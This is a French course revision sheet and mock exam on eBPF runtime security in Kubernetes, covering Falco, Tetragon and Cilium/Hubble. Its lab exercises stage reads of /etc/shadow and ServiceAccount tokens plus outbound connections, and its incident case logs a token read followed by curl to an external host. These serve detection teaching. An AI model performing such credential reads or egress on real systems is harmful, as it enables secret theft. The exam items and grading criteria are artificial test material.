1. Un namespace isole des ressources Kubernetes, mais les nœuds, les DaemonSets, le trafic et les identités restent partagés ; un pod privilégié ou un accès au nœud voit l'hôte. L'isolation exige RBAC étroit, admission (Pod Security, politiques), politiques réseau Cilium allow-list et chiffrement, séparation des ServiceAccounts et secrets, filtrage des données par tenant dans le pipeline OTel et accès restreints au SIEM, voire des pools de nœuds dédiés pour les charges les plus sensibles.
2. En normalisant les événements avec une clé de déduplication (règle, pod UID, processus/`exec_id`, fenêtre UTC) et en conservant la source de chaque preuve. L'alerte corrélée cite les deux événements comme deux captures du même fait, pas comme deux comportements distincts ; un événement sans source traçable est écarté ou marqué comme non attribué.
3. La rétention dépend de la valeur de preuve et des obligations : les événements volumineux et banals restent chauds peu de temps (7 à 30 jours) car leur valeur décroît vite ; les événements critiques et alertes sont conservés 90 jours à quelques années ; les preuves d'incident et pièces comptables ou réglementaires suivent la politique légale (souvent plusieurs années) dans une archive immuable. Le coût se justifie par la classe de données, le risque de non-conservation, la fréquence d'accès et l'utilisation d'un stockage froid ou immuable pour les longues durées.
4. Par exemple : disponibilité de collecte ≥ 99,9 % (heartbeat par source), perte d'événements critiques < 0,01 % (compteur émis/reçu), latence de détection critique p99 < 60 s. Une alerte de budget ou un dépassement du seuil déclenche une page, une revue de capacité (buffers, files, CPU, SIEM) et le gel des règles non critiques ; la cause et l'action sont consignées dans le journal UTC. Un SLO de couverture (agents prêts sur nœuds attendus) complète le dispositif.
5. Détecter via Hubble/alertes et confirmer le flux coupé ; prévenir l'astreinte et le trading ; restaurer immédiatement la politique précédente depuis Git (revert du commit fautif ou rollback GitOps), sans supprimer les journaux. Vérifier les flux avec un test positif, contrôler les verdicts Hubble, archiver les événements et la politique ayant causé l'incident, puis documenter la décision en UTC. Délai cible : quelques minutes en heures de marché, avec critère de déclenchement objectif et sans réunion supplémentaire ; un test de rollback est rejoué en lab avant de réappliquer une politique corrigée.

</details>

# À retenir — Sécurité runtime & observabilité eBPF

Cette fiche condense les mécanismes du cours pour réviser avant un entretien, une revue de risque ou un incident runtime. Elle relie chaque outil à ce qu'il voit, à son coût et à sa preuve. Elle ne remplace pas les TP : charger une sonde, mesurer un coût et rater un test négatif installent la méthode.

## Les notions expliquées simplement

### 1. eBPF
eBPF (extended Berkeley Packet Filter) est un mécanisme du noyau Linux qui permet d'exécuter des programmes vérifiés, puis JIT-compilés (compilés à la volée en code natif), à des points précis du noyau. Au lieu de fouiller les journaux après coup, on installe un capteur programmable sur un événement comme l'exécution d'un processus ou l'ouverture d'un fichier. **Pourquoi ça compte en production/hedge fund :** un seul agent noyau peut observer processus, fichiers, réseau et appels système, mais le coût réel dépend du hook choisi et de sa fréquence, pas d'une magie « gratuite ».

### 2. Hooks eBPF
Un hook est le point d'ancrage où le programme eBPF s'exécute : tracepoint (événement stable), kprobe (appel noyau précis mais fragile), fentry/fexit (via BTF), uprobe (fonction utilisateur), LSM (Linux Security Module, pour refuser une action) ou cgroup/XDP/tc (réseau et conteneurs). C'est choisir entre une caméra fixe bien placée et une caméra collée sur un fil qui peut bouger à chaque mise à jour du noyau. **Pourquoi ça compte en production/hedge fund :** un hook chaud s'exécute à chaque occurrence même quand le filtre rejette, donc le mauvais choix crée du CPU, du jitter et des pertes d'événements invisibles.

### 3. BTF, CO-RE et verifier
BTF (BPF Type Format) décrit les types du noyau, CO-RE (Compile Once, Run Everywhere) réécrit les offsets pour que le même programme s'adapte à plusieurs noyaux, et le verifier est le contrôleur du noyau qui garantit la sûreté mémoire avant chargement. CO-RE est un adaptateur universel de prise, pas une garantie que la prise existe encore ni que la règle est juste. **Pourquoi ça compte en production/hedge fund :** le verifier n'empêche ni les faux positifs ni un coût excessif, et il faut tester le chargement sur le noyau réel de chaque serveur.

### 4. Maps, ring buffer et pertes silencieuses
Les maps sont des tables en mémoire partagées entre le noyau et l'espace utilisateur ; le ring buffer est un tampon circulaire qui transporte les événements vers l'agent, et les maps per-CPU ou LRU réduisent les conflits mais peuvent évincer des entrées. Imaginez un entonnoir : si l'agent exporte plus lentement que le noyau ne produit, le trop-plein disparaît sans crier. **Pourquoi ça compte en production/hedge fund :** une alerte absente ne prouve pas une activité absente ; surveiller les compteurs de drops et privilégier les compteurs agrégés au `printf` par événement est vital.

### 5. Identifiants stables et cardinalité
Un PID (Process Identifier) dépend du namespace et peut être recyclé, `comm` est tronqué et modifiable, tandis que le cgroup, le pod UID et la fenêtre temporelle sont des identifiants plus fiables. C'est la différence entre reconnaître quelqu'un par son prénom (ambigu) et par son matricule (unique). **Pourquoi ça compte en production/hedge fund :** corréler par PID seul pointe le mauvais processus ou le mauvais pod ; mesurer les percentiles (dont le p99) et agréger par service évite aussi une explosion de cardinalité.

### 6. Falco
Falco est un agent de détection runtime qui évalue des règles YAML sur des événements noyau (fichiers, syscalls, processus) et alerte sans bloquer ; le module `modern_ebpf` exige BTF et un noyau récent. Une règle, une macro, une liste et une exception s'apprennent comme des règles d'incendie : une exception est un trou de détection documenté, à garder étroite, nommée et testée avec un cas voisin. **Pourquoi ça compte en production/hedge fund :** désactiver une règle au premier faux positif crée un angle mort permanent, et Falco ne remplace pas un mécanisme de blocage.

### 7. Tetragon
Tetragon observe puis peut agir dans le noyau via une `TracingPolicy`, qui associe des hooks, des sélecteurs et une action `Post` (observer), `Sigkill`, `Signal` ou `Override`. Plusieurs sélecteurs se combinent en OR et les filtres d'un même sélecteur en AND, comme une liste d'invités où chaque ligne est un groupe et chaque condition un critère. **Pourquoi ça compte en production/hedge fund :** `Post` n'arrête rien et `Sigkill` n'annule pas une opération déjà commencée ; on commence donc en observation avec un ciblage étroit avant de bloquer.

### 8. Cilium, identités et politiques réseau
Cilium fait du réseau Kubernetes un contrôle par identité issue des labels plutôt que de l'IP, et une politique qui sélectionne un endpoint en ingress ou egress bascule cette direction en allow-list. Un contrôleur de politique réseau (CNP, CiliumNetworkPolicy) fonctionne comme un portier qui ne laisse passer que les personnes et les destinations listées, et les politiques se cumulent en union. DNS, L7 (couche applicative), chiffrement WireGuard/IPsec et mTLS applicatif restent des couches distinctes. **Pourquoi ça compte en production/hedge fund :** une règle DNS n'autorise pas l'IP résolue, des labels absents peuvent rendre une politique inopérante, et un flux vide ne prouve pas l'absence de trafic.

### 9. Corrélation et preuve
Aucun capteur ne voit tout : Falco voit fichiers et syscalls, Tetragon processus et actions, Hubble réseau, et l'audit Kubernetes l'API. La détection utile vient de la corrélation de ces sources autour d'une identité stable, normalisée en UTC, sans effacer les sources originales, et d'artefacts hachés. **Pourquoi ça compte en production/hedge fund :** collecter avant de supprimer un pod et conserver la chronologie permet de reconstruire une attaque sur une stratégie ou un portefeuille, et de fournir des preuves exploitables.

### 10. Coût, SLO et multi-tenant
Le coût eBPF se démontre avec des chiffres : nombre de hooks, fréquence, filtres, buffers et volume d'export, mesurés avant/après sur une charge représentative avec un SLO (Service Level Objective, objectif de niveau de service) dédié aux pertes. Un namespace Kubernetes seul n'est pas une frontière de sécurité multi-tenant, et un capteur installé sur un hôte compromis ne peut pas être l'unique preuve. **Pourquoi ça compte en production/hedge fund :** sur des charges de marché sensibles au jitter, versionner les politiques, déployer en canari et prouver la rétention sont aussi importants que la détection elle-même.

## L'essentiel en 10 idées

1. **eBPF transforme le noyau en capteur programmable.** Un programme vérifié, JIT-compilé et attaché à un hook lit le contexte, filtre et agrège avant l'espace utilisateur. Ce n'est ni un module noyau ni une sécurité gratuite : le coût dépend du hook, de la fréquence et du volume remonté.

2. **Le choix du hook est la première décision de coût et de stabilité.** Tracepoint stable, kprobe précis mais fragile, fentry/fexit via BTF, uprobe utilisateur, LSM pour refuser, cgroup/XDP/tc pour le réseau. Un hook chaud s'exécute à chaque occurrence même si le filtre rejette.

3. **BTF et CO-RE améliorent la portabilité, pas la vérité.** CO-RE adapte les offsets des types, pas l'existence d'un symbole, les helpers ni la sémantique d'un hook. Le verifier garantit la sûreté mémoire, pas la justesse de la règle ; testez le chargement sur le noyau cible.

4. **Maps et buffers sont finis ; les pertes sont silencieuses.** Ring buffer, maps per-CPU, LRU qui évince sans prévenir : un producteur plus rapide que l'agent perd des événements. Une alerte absente ne prouve pas une activité absente ; surveillez les drops et préférez les compteurs agrégés au `printf` par événement.

5. **Corrélez par identifiants stables, pas par nom.** Le PID dépend du namespace et est recyclé, `comm` est tronqué et modifiable ; utilisez cgroup, pod UID et fenêtre temporelle. Mesurez les percentiles et agrégez par service pour éviter la cardinalité.

6. **Falco détecte et alerte, il ne bloque pas.** `modern_ebpf` exige BTF et un noyau récent ; règles, macros, listes et exceptions doivent être testées. Une exception est un trou de détection documenté : étroite, nommée, testée avec un cas voisin ; désactiver une règle crée un angle mort.

7. **Tetragon observe puis applique des actions dans le noyau.** Une `TracingPolicy` associe hooks, sélecteurs et action `Post`, `Sigkill`, `Signal` ou `Override`. Plusieurs sélecteurs sont des OR, les filtres d'un sélecteur sont des AND ; `Post` n'arrête rien et `Sigkill` n'annule pas une opération commencée. Commencez en observation, avec un ciblage étroit.

8. **Cilium fait du réseau un contrôle par identité.** L'identité vient des labels, pas de l'IP ; une politique qui sélectionne un endpoint en ingress ou egress bascule cette direction en allow-list. DNS, L7, chiffrement WireGuard/IPsec et mTLS applicatif sont des couches distinctes ; les politiques se cumulent en union.

9. **La détection utile vient de la corrélation et de la preuve.** Falco voit fichiers et syscalls, Tetragon processus et actions, Hubble réseau, l'audit Kubernetes l'API : aucun ne voit tout. Normalisez en UTC, dédupliquez sans effacer les sources, collectez avant de supprimer un pod et hachez les artefacts ; le kill switch reste gradué, testé et réversible.

10. **Le coût et la conformité se démontrent avec des chiffres.** Additionnez hooks, filtres, buffers et export ; mesurez avant/après sur une charge représentative et surveillez les pertes avec un SLO dédié. Un namespace ne suffit pas au multi-tenant, et un capteur sur hôte compromis ne peut être la seule preuve ; versionnez politiques, canari et rétention.

## Le modèle mental en une page

```text
Processus / syscalls / réseau / API Kubernetes
        │
        ▼
Hook eBPF (tracepoint, kprobe, fentry, LSM, cgroup, tc/XDP)
        │  filtre + agrégation dans le noyau
        ▼
Maps + ring buffer ──► agent (Falco, Tetragon, Cilium/Hubble, OTel)
                             │
              ┌──────────────┴──────────────┐
              ▼                             ▼
        détection / SIEM            enforcement (Tetragon, LSM, CNP)
```

Le schéma sépare le chemin d'observation du chemin d'action : une alerte n'arrête rien sans mécanisme d'enforcement. Les pertes se produisent entre le hook, le buffer et l'export ; la corrélation relie plusieurs capteurs autour d'une identité stable.

## Gestes et commandes réflexes

| Situation | Commande / action | Ce qu'on regarde | Piège |
|---|---|---|---|
| Vérifier les prérequis | `uname -r` ; `test -r /sys/kernel/btf/vmlinux` ; `cat /proc/sys/kernel/unprivileged_bpf_disabled` | BTF, capacités, cgroup v2 | croire que root suffit |
| Explorer un hook | `bpftrace -l 'tracepoint:syscalls:*exec*'` | disponibilité, format des champs | choisir un kprobe fragile |
| Mesurer une fréquence | `bpftrace -e 'tracepoint:... { @ = count(); }'` | compteur agrégé | `printf` par événement chaud |
| Voir les programmes chargés | `bpftool prog list` ; `bpftool link list` | agents, hooks, maps | supprimer un programme inconnu |
| Diagnostiquer un rejet | `dmesg` ou `journalctl -k` puis filtrer `bpf` | verifier, helper, symbole | accuser la règle plutôt que le chargement |
| Santé Falco | `kubectl -n falco logs ds/falco -c falco --tail=120` | driver, règles chargées, drops | baisser `priority` sans mesurer |
| Tester une règle Falco | déclenchement contrôlé, puis cas voisin | alerte attendue, non-blocage | désactiver la règle au premier faux positif |
| Observer avec Tetragon | `tetra getevents -o compact --pods <pod>` | `process_exec`, arguments, action | passer directement en `Sigkill` |
| Appliquer avec Tetragon | `TracingPolicyNamespaced`, `podSelector`, chemin unique | processus tué (`137`/`143`), portée | sélecteur sans filtre ou cluster-scoped |
| Prouver un refus réseau | `hubble observe --verdict DROPPED` ; `cilium policy get` | identité, union, verdict | labels absents ; flux vide ≠ absence |
| Collecter les preuves | `date -u` ; `kubectl get pod -o yaml` ; logs ; `sha256sum` | source, heure UTC, hash | supprimer le pod avant collecte |
| Résoudre un PID | `/proc/<pid>/cgroup` ; `crictl inspect` | cgroup, container ID, pod UID | PID namespace, nom recyclé |

## Erreurs fréquentes et corrections

| Erreur | Conséquence | Correction |
|---|---|---|
| Kprobe global sur `vfs_read` | CPU et volume d'événements explosent | tracepoint ciblé, filtre cgroup/PID ou LSM |
| Croire eBPF gratuit | jitter et pertes invisibles | mesurer hook, fréquence, p99 et drops |
| Confondre Falco et blocage | action malveillante déjà exécutée | Tetragon, LSM, politique réseau ou Talon |
| Désactiver une règle ou exception large | angle mort permanent | exception étroite testée avec un voisin |
| `Sigkill` cluster-wide sans ciblage | processus critiques tués | `Post` d'abord, namespaced, chemin unique |
| Corréler par PID seul | mauvaise cible, pod recyclé | cgroup, container ID, pod UID, UTC |
| Supprimer le pod avant les preuves | preuve détruite | quarantaine, collecte et hash préalables |
| Namespace seul comme isolation | fuite entre tenants | RBAC, admission, filtrage pipeline et SIEM |

## Ce qu'il faut savoir expliquer à l'oral

**Pourquoi eBPF plutôt qu'un agent `ptrace` ?** Le programme s'exécute dans le noyau, au point d'événement, sans arrêter le processus cible. Le filtrage et l'agrégation précèdent l'espace utilisateur, avec un agent unique pour processus, fichiers, réseau et syscalls.

**CO-RE suffit-il pour être portable ?** Non : il adapte les offsets des types du BTF, pas l'existence d'un symbole, les helpers autorisés ou la sémantique d'un hook. Testez le chargement sur chaque noyau cible.

**Que garantit exactement le verifier ?** La sûreté mémoire, les bornes de boucles, la validité des pointeurs et l'usage des helpers. Il ne garantit ni la justesse de la règle, ni l'absence de faux positifs, ni un coût acceptable.

**Quelle différence entre Falco et Tetragon ?** Falco évalue des règles YAML et alerte sans bloquer ; Tetragon déclare des hooks et peut agir dans le noyau. On détecte avec l'un, on applique avec l'autre après observation.

**Pourquoi des événements disparaissent-ils sans erreur ?** Parce que le ring buffer ou l'agent est plein, ou que l'export ralentit. Sans compteur de drops et SLO dédié, une alerte absente est interprétée à tort comme une absence d'activité.

**Comment fonctionne une allow-list Cilium ?** Dès qu'une politique sélectionne un endpoint dans une direction, seuls les flux autorisés passent dans cette direction ; les politiques s'unionnent. Une règle DNS n'autorise pas l'IP résolue, et une ancienne politique peut autoriser ce que l'on croit bloquer.

**Comment relier un événement noyau à un pod ?** On combine PID hôte, cgroup v2, identifiant de conteneur et pod UID via l'API Kubernetes. Le PID seul ne suffit pas : il change de namespace et peut être recyclé.

**Comment prouver le coût et l'isolation ?** On mesure avant/après sur une charge représentative, la distribution et les drops, puis on démontre le multi-tenant par RBAC, admission, filtrage et SIEM séparés. Un namespace seul n'est pas une frontière.

## Mini-scénario

03 h 05, Falco alerte sur un shell lancé dans un conteneur de pricing ; Hubble montre en parallèle des requêtes DNS inhabituelles.

1. **Qualifier l'alerte.** Vérifiez pod UID, cgroup, image et processus parent, puis les compteurs de drops et un test voisin. On distingue un shell interactif d'un faux positif légitime avant d'agir.
2. **Préserver les preuves.** Copiez événements Falco, Tetragon, Hubble, audit Kubernetes, YAML du pod et journaux en UTC, puis hashez. Ne supprimez pas le pod : sa couche inscriptible est une preuve.
3. **Confiner progressivement.** Appliquez une politique Cilium d'egress limitée, révoquez le jeton du ServiceAccount et isolez le workload. Le confinement précède la remédiation et reste réversible.
4. **Reconstruire la chronologie.** Corrélez `execve`, lectures sensibles, connexions sortantes et appels API par pod UID. Cherchez processus enfants, persistances et autres pods portant la même image.
5. **Éradiquer et restaurer.** Remplacez l'image compromise, déployez un pod sain, faites tourner les identifiants et vérifiez le refus de l'ancien jeton. Prouvez détection et blocage par tests positif et négatif.
6. **Améliorer et documenter.** Mettez à jour règles et exceptions, ajoutez un SLO de perte d'événements et un canari. Consignez chronologie, preuves et actions correctives pour DORA/NIS2.

## Si vous ne retenez que cinq choses

- eBPF est un capteur noyau programmable, pas une sécurité gratuite : le coût dépend du hook et de la fréquence.
- Une alerte absente ne prouve rien sans mesure des drops et de la santé de l'agent.
- Falco détecte, Tetragon et LSM appliquent, Cilium contrôle le réseau.
- Une politique ou exception se teste par cas positif, cas négatif et cas voisin.
- On préserve avant de supprimer, on confine avant de remédier et on corrèle par identité stable.

# Examen final — Sécurité runtime & observabilité eBPF

**Durée : 2 heures. Barème : 100 points. Seuil de réussite : 67/100.**

Cet examen blanc couvre l'ensemble du cours : fondations eBPF et observabilité, Falco, Tetragon, Cilium/Hubble, détection et réponse à incident, ainsi que les notions d'exploitation vues dans les modules 7 et 8. Les trois parties sont obligatoires. Les questions courtes se traitent sans outil ; les exercices pratiques se réalisent sur le cluster de laboratoire fourni ; le cas d'incident se traite sur documents.

**Conditions.** Documents et notes du cours autorisés. Travail individuel, sans accès Internet hors documentation locale. Les commandes destructives sont limitées au cluster `exam` et aux namespaces indiqués. Aucun secret réel, aucune donnée personnelle, aucun accès à un système de production. Le corrigé détaillé est renvoyé à l'**annexe E** ; ce sujet ne contient que les énoncés et les critères de correction.

| Partie | Contenu | Points | Temps conseillé |
|---|---|---|---|
| 1 | Questions courtes | 20 | 20 min |
| 2 | Exercices pratiques sur cluster/lab | 60 | 70 min |
| 3 | Cas d'incident | 20 | 30 min |
| **Total** | | **100** | **120 min** |

**Matériel du lab.** Un cluster kind nommé `exam` (un nœud de contrôle, noyau Linux avec BTF), `kubectl`, `helm`, `cilium`/`hubble`, `bpftool`, `bpftrace`, `jq`, `sha256sum` et un dépôt local contenant les charts et exemples du cours. Les espaces de travail sont sous `/exam/rendu/` ; créez-le au début de l'épreuve. Les noms de métriques et les versions varient : documentez la version que vous utilisez. Sauf mention contraire, chaque exercice demande un manifeste, une commande ou une preuve, pas seulement une réponse orale.

## Partie 1 — Questions courtes (20 points)

Chaque question vaut 2 points. Répondez en 3 à 5 lignes maximum, de manière précise et justifiée. Les réponses sans justification concise ne sont pas créditées.

1. Un programme doit détecter l'écriture dans un fichier sensible par un processus précis. Comparez un kprobe sur `vfs_write`, un tracepoint et un hook LSM, en indiquant un avantage et un risque de stabilité ou de portée pour chacun.
2. Expliquez le rôle des maps et du ring buffer dans un programme eBPF de sécurité. Pourquoi un buffer plus grand ne garantit-il pas l'absence de pertes, et quel indicateur surveillez-vous ?
3. Quelle différence entre la sonde Falco `modern_ebpf` et `kmod` ? Pourquoi une exception Falco doit-elle préciser un périmètre étroit et une date d'expiration ?
4. Expliquez la différence entre les actions Tetragon `Post`, `Sigkill` et `Override`. Pourquoi `Sigkill` sur un appel `write` ne garantit-il pas que rien n'a été écrit ?
5. Expliquez comment Cilium applique une politique `CiliumNetworkPolicy` en allow-list à un endpoint, et pourquoi l'identité dérivée des labels n'est pas une adresse IP.
6. Que voit Hubble et que ne voit-il pas ? Donnez deux exemples de preuves que Hubble peut fournir et un angle mort réseau ou applicatif.
7. Quelles clés utilisez-vous pour corréler un événement Falco, un événement Tetragon et un flux Hubble portant sur la même action, sans créer de faux rapprochement ? Définissez la fenêtre horaire et la synchronisation.
8. Décrivez la chaîne de preuve à constituer après la détection d'une lecture de jeton de ServiceAccount dans un pod. Quels éléments sont nécessaires pour qu'un artefact soit défendable devant un auditeur ?
9. Un flux de 4 000 événements/s de 900 octets part vers un SIEM. Donnez la formule de volume journalier, estimez l'ordre de grandeur et proposez deux leviers de maîtrise des coûts qui ne suppriment pas la couverture des sources critiques.
10. Citez trois limites d'une plateforme multi-tenant fondée sur des DaemonSets eBPF partagés et une mesure d'architecture pour chacune.

## Partie 2 — Exercices pratiques sur cluster/lab (60 points)

Les cinq exercices sont indépendants sur le plan fonctionnel mais partagent le cluster `exam`. Créez un namespace ou un préfixe par exercice, conservez vos manifests et preuves sous `/exam/rendu/exA` à `/exam/rendu/exE`, et nettoyez vos ressources à la fin de chaque exercice sauf si l'énoncé demande de les conserver pour une preuve. Pour chacun, joignez un court fichier `rapport.md` donnant les commandes clés, les résultats observés et les limites constatées. Les points sont attribués selon les critères indiqués ; le détail de correction figure en annexe E.

**Préparation.** Vérifiez le contexte, la version du noyau, BTF et l'accès au cluster. Documentez la version de chaque composant installé ou utilisé.

```bash
kubectl config current-context
kubectl get nodes -o wide
uname -r
test -r /sys/kernel/btf/vmlinux && echo "BTF_OK"
mkdir -p /exam/rendu
```

### Exercice A — eBPF et observabilité runtime (12 points)

**Contexte.** Vous devez instrumenter l'exécution de processus et l'ouverture de fichiers dans un pod de test, mesurer le coût de la sonde et distinguer ce qui est filtré dans le noyau de ce qui est transporté.

**Travail demandé.**

1. Lancez un pod de test `lab-obs` dans un namespace `exam-obs` qui exécute une boucle contrôlée de commandes (`sh -c 'while true; do /bin/true; cat /etc/hostname >/dev/null; sleep 0.2; done'` ou équivalent). Définissez un filtre par PID ou cgroup pour ne voir que ce pod.
2. Avec `bpftrace` ou un outil disponible, collectez le nombre d'appels `execve` et d'ouvertures de fichiers du pod pendant 20 secondes, puis arrêtez la collecte.
3. Relevez le volume d'événements, le CPU de votre sonde (ou du processus de collecte) et les éventuelles pertes ou erreurs. Comparez avec une collecte sans filtre ou avec un filtre plus large, sur une durée identique.
4. Ajoutez une mesure ou une observation sur le chemin d'un autre processus ou d'un autre conteneur du nœud pour démontrer la portée réelle du hook et l'effet du filtre.

**Rendus attendus.** Le manifeste du pod, la commande ou le script de collecte, les compteurs obtenus (avec et sans filtre), une estimation du coût, et un paragraphe sur la limite de votre mesure (charge synthétique, machine partagée, échantillonnage). **Critères (12 pts).** Filtrage et portée maîtrisés (4), comptage et preuve du volume (3), mesure ou estimation de coût et de pertes (3), analyse des limites et test négatif ou comparatif (2).

### Exercice B — Falco : règle, exception et preuve de non-blocage (12 points)

**Contexte.** Falco doit détecter la lecture d'un fichier sensible dans un conteneur, sans bloquer l'action et sans alerter sur une commande d'exploitation légitime autorisée.

**Travail demandé.**

1. Vérifiez ou installez Falco dans le cluster de lab avec la sonde `modern_ebpf` (ou `auto` si nécessaire). Documentez le driver effectif et l'état du DaemonSet.
2. Écrivez une règle personnalisée qui alerte lorsqu'un processus lit `/etc/shadow` dans un conteneur. Créez un pod de test et déclenchez le cas positif avec une commande qui lit ce fichier (l'échec de permission éventuel ne doit pas empêcher l'observation de la tentative si la règle cible l'ouverture).
3. Écrivez une exception étroite pour une commande légitime de votre choix (par exemple un binaire et un namespace précis) et prouvez que l'alerte disparaît pour ce cas tout en restant active pour un autre processus ou un autre chemin.
4. Montrez que l'action n'est pas bloquée : la commande s'exécute et son code de retour est cohérent. Vérifiez si des erreurs de chargement de règles ou des drops sont visibles dans les journaux ou métriques.

**Rendus attendus.** Les fichiers de règles/valeurs, extraits de logs avant/après exception, test négatif, code de sortie de la commande et méthode de vérification des drops. **Critères (12 pts).** Driver et déploiement vérifiés (3), règle positive fonctionnelle (3), exception étroite et test négatif (3), preuve de non-blocage et vérification des pertes/erreurs (3).

### Exercice C — Tetragon : observation puis enforcement ciblé (12 points)

**Contexte.** Vous devez détecter l'exécution d'un binaire de test puis empêcher son exécution, en démontrant que les processus légitimes ne sont pas affectés.

**Travail demandé.**

1. Créez un namespace `exam-tetragon` et une politique `TracingPolicyNamespaced` ou une politique avec un sélecteur de pod étroit qui observe l'exécution de `/tmp/exam-deny` avec l'action `Post`. Vérifiez l'événement avec la CLI ou les journaux d'export.
2. Écrivez un test positif (le binaire est exécuté et l'événement apparaît) et un test négatif (un binaire autorisé s'exécute sans événement ou avec le comportement attendu).
3. Créez une seconde politique ou modifiez la première pour appliquer `Sigkill` uniquement au binaire de test dans ce namespace. Vérifiez le code de sortie ou le signal du processus tué et l'absence d'impact sur le processus légitime.
4. Désactivez ou supprimez la politique d'enforcement et montrez que l'exécution redevient possible. Conservez une preuve du retour arrière.

**Rendus attendus.** Les deux politiques, la commande de test, les événements, les codes de sortie, la preuve de non-impact et la preuve de rollback. **Critères (12 pts).** Politique d'observation correctement ciblée (3), test positif et négatif (3), enforcement ciblé prouvé et non destructif pour le reste du namespace (3), rollback et analyse de risque (3).

### Exercice D — Cilium et Hubble : isolement et preuve réseau (12 points)

**Contexte.** Deux applications `app-a` et `app-b` doivent communiquer uniquement selon une règle explicite : `app-a` peut joindre `app-b` sur le port HTTP, mais `app-b` ne peut pas initier de flux vers un service tiers ou vers `app-a`.

**Travail demandé.**

1. Créez un namespace `exam-net` avec deux déploiements et Services exposant chacun une page HTTP. Vérifiez que Cilium et Hubble sont opérationnels.
2. Appliquez une politique `CiliumNetworkPolicy` en allow-list qui autorise le flux requis et refuse le reste. Testez le flux autorisé et un flux non autorisé (par exemple de `app-b` vers `app-a`, ou vers un autre namespace). Prouvez le refus avec le verdict Hubble adapté.
3. Ajoutez si possible une règle DNS ou L7 ciblée et montrez qu'elle n'ouvre que ce qui est nécessaire. Montrez un test négatif hors de la règle.
4. Supprimez la politique et vérifiez que le comportement revient à l'état antérieur ; documentez ce que vous auriez dû vérifier avant de l'appliquer en production.

**Rendus attendus.** Les manifests, les commandes `hubble observe` et leurs sorties, les codes de retour des tests, la preuve du retrait de la politique et une note de risque. **Critères (12 pts).** Connectivité initiale prouvée (2), politique allow-list fonctionnelle (4), refus prouvé et test négatif (3), retrait/rollback et analyse de risque (3).

### Exercice E — Détection, corrélation et réponse (12 points)

**Contexte.** Dans le namespace `exam-net`, créez un pod `victim` avec un ServiceAccount et un pod `attacker` qui lit le jeton du ServiceAccount, exécute un outil réseau et tente une sortie vers un service de test local. Vous devez détecter, corréler, confiner et préserver les preuves.

**Travail demandé.**

1. Déclenchez une séquence contrôlée : lecture du jeton, exécution d'un binaire réseau, tentative de connexion sortante. Captez les événements avec au moins deux sources disponibles (Falco, Tetragon, Hubble, audit Kubernetes local selon l'environnement).
2. Construisez un tableau de corrélation horodaté UTC avec source, pod UID, processus ou `exec_id`, action et clé de jointure. Indiquez explicitement ce qui est une confirmation du même fait et ce qui est un fait distinct.
3. Produisez une alerte enrichie (sévérité, tenant, actif, résumé, preuves et propriétaire) et expliquez la déduplication mise en œuvre ou proposée.
4. Confinez le pod sans le supprimer : isolez le réseau et vérifiez qu'il reste en cours d'exécution tout en refusant la sortie. Collectez avant ou pendant l'action les éléments de preuve disponibles, puis calculez leurs hashes. Rédigez un début de chronologie et une décision de confinement horodatée UTC.

**Rendus attendus.** Les manifests du scénario, les événements bruts, le tableau de corrélation, l'alerte enrichie, le manifeste de quarantaine, le verdict Hubble, la preuve de pod toujours actif, les hashes et le journal de décision. **Critères (12 pts).** Scénario reproductible (2), corrélation UTC sans double comptage (3), alerte priorisée et dédupliquée (2), confinement sans destruction et preuve réseau (3), collecte hashée et chronologie (2).

## Partie 3 — Cas d'incident (20 points)

**Contexte.** La société fictive **Meridian Quant** exploite un cluster `prod-eu` avec les tenants `trading-a` et `research-b`. Le lundi 15 juin 2026, pendant l'ouverture des marchés, le SOC reçoit plusieurs signaux. Le pod `risk-worker-7c9` du namespace `trading-a` traite des calculs de risque ; il utilise le ServiceAccount `risk-worker`. Un ingénieur a déployé la veille une mise à jour de cette application sans revue de sécurité. Le SOC dispose de Falco, Tetragon, Hubble, de l'audit Kubernetes et d'un SIEM corrélé. Les horloges des nœuds sont synchronisées par NTP, mais un contrôle a montré un écart de +3 secondes sur le nœud `prod-node-2` qui héberge le pod ; les événements de ce nœud sont horodatés localement en UTC+02 dans une partie des exports, selon une anomalie de collecte connue mais non corrigée.

**Éléments recueillis (extraits non exhaustifs).**

```text
09:31:02Z  Falco      Read sensitive file untrusted
           pod=risk-worker-7c9 ns=trading-a container=app
           proc=cat file=/var/run/secrets/kubernetes.io/serviceaccount/token
           source=node=prod-node-2 clock=node-local+02 (a convertir)

09:31:03Z  Tetragon   execve /usr/bin/curl
           pod=risk-worker-7c9 ns=trading-a parent=/bin/sh
           exec_id=exec-7f3a node=prod-node-2 clock=node-local+02

09:31:05Z  Hubble     ALLOWED risk-worker-7c9 -> 10.244.4.17:443
           ns=trading-a dns=telemetry-sync.example.net
           node=prod-node-2

09:32:10Z  Audit K8s  get secrets ns=trading-a user=system:serviceaccount:trading-a:risk-worker
           sourceIP=10.244.3.21

09:33:00Z  SIEM       deux alertes high ouvertes : une Falco, une Tetragon,
           même pod, même minute, aucune correlation_id commune

09:36:00Z  Plateforme le Deployment risk-worker est en cours de rollback
           manuel par l'ingenieur ; un nouveau pod risk-worker-8d2 est cree
           et l'ancien pod risk-worker-7c9 est supprime a 09:36:20Z

09:37:00Z  Metriques  OTel Collector prod-node-2 : file locale 312 Mo,
           export_failed_log_records en hausse depuis 09:20Z,
           Falco drops=0, Tetragon ringbuf drops=14 (cumul depuis 09:00)
```

**Question 1 — Triage et chronologie (6 points).** Reconstruisez une chronologie en UTC des événements pertinents, en corrigeant l'écart horaire et en signalant les incertitudes. Classez les événements selon une matrice ou des tactiques ATT&CK pertinentes. Identifiez les confirmations, les doublons probables, les faits manquants et l'impact potentiel sur le trading ou les secrets. Précisez les hypothèses que vous ne pouvez pas confirmer avec ces seuls extraits.

**Question 2 — Collecte, confinement et décision (6 points).** L'ingénieur vous appelle à 09:36 pour savoir s'il faut supprimer immédiatement le pod. Rédigez la conduite à tenir : ordre des actions, éléments à collecter avant toute suppression, mesures de confinement graduées, traitement du jeton du ServiceAccount et des flux sortants, conditions pour tuer un processus ou préserver le pod, et journal de décision attendu. Justifiez ce que vous ne faites pas et pourquoi.

**Question 3 — Détection, corrélation et limites (4 points).** Proposez une règle ou une logique de corrélation qui regroupe ces signaux en une alerte de haute confiance sans compter deux fois la même action. Expliquez comment vous détecteriez le même comportement si le binaire réseau était renommé ou si le chiffrement empêchait l'inspection L7. Identifiez au moins trois angles morts ou limites révélés par l'épisode (horloges, pipeline, buffer, rétention, etc.) et une mitigation pour chacun.

